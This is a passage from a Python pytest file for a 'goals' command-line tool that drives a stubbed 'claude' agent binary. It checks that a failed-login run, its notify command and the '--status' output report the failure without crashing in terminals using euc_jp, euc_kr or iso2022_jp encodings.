    ({"PYTHONIOENCODING": "euc_jp"}, "euc_jp", SAID, SAID_ESCAPED),
    ({"LC_ALL": "ja_JP.eucJP"}, "euc_jp", SAID, SAID_ESCAPED),
    ({"PYTHONIOENCODING": "euc_kr"}, "euc_kr", SAID_KO, SAID_KO_ESCAPED),
    ({"LC_ALL": "ko_KR.eucKR"}, "euc_kr", SAID_KO, SAID_KO_ESCAPED),
    ({"PYTHONIOENCODING": "iso2022_jp"}, "iso2022_jp", SAID, SAID_ESCAPED),
], ids=["euc_jp output", "euc_jp locale", "euc_kr output", "euc_kr locale",
        "iso-2022-jp output"])
def test_a_run_that_fails_to_log_in_ends_whole_in_a_terminal_that_cannot_show_its_reason(
        tmp_path, terminal, codec, said, shown) -> None:
    # The command's own end report, its notify command, and `--status` afterwards, in a
    # process whose stdout raises on a character it cannot encode.
    if "LC_ALL" in terminal and not locale_exists(terminal["LC_ALL"]):
        pytest.skip(f"this machine has no {terminal['LC_ALL']} locale")
    folder = goal_repo(tmp_path)
    claude = tmp_path / "bin" / "claude"
    claude.parent.mkdir()
    claude.write_text(LOGIN_FAILS.format(python=sys.executable, text=said), encoding="utf-8")
    claude.chmod(0o755)
    command, seen = notify_cmd(tmp_path)
    env = {name: value for name, value in os.environ.items()
           if name not in ("PYTHONIOENCODING", "PYTHONUTF8", "LC_ALL", "LC_CTYPE", "LANG")}
    env.update(terminal, PYTHONPATH=str(SRC), PYTHONDONTWRITEBYTECODE="1")
    if "LC_ALL" in terminal:  # UTF-8 mode, on by default from 3.15, would overrule the locale
        env["PYTHONUTF8"] = "0"
    goals = [sys.executable, "-c", "from goals.cli import app; app()", "run"]

    ran = subprocess.run([*goals, "--unattended", "--max-usd", "2", "--max-steps", "1",
                          "--claude-bin", str(claude), "--notify-cmd", command],
                         cwd=folder, env=env, capture_output=True)
    status = subprocess.run([*goals, "--status"], cwd=folder, env=env, capture_output=True)

    for done in (ran, status):
        assert b"Traceback" not in done.stderr, done.stderr.decode("utf-8", "replace")
    assert ran.returncode == AGENT_ERROR, ran.stderr
    assert f"success (API status None): {shown}" in ran.stdout.decode(codec)
    notified = json.loads(seen.read_text())["env"]  # the command ran, with the loop's exit code
    assert notified["GOALS_RUN_EXIT"] == str(AGENT_ERROR)
    assert "Not logged in" in notified["GOALS_RUN_MESSAGE"]
    assert status.returncode == 0, status.stderr
    assert f"success (API status None): {shown}" in status.stdout.decode(codec)
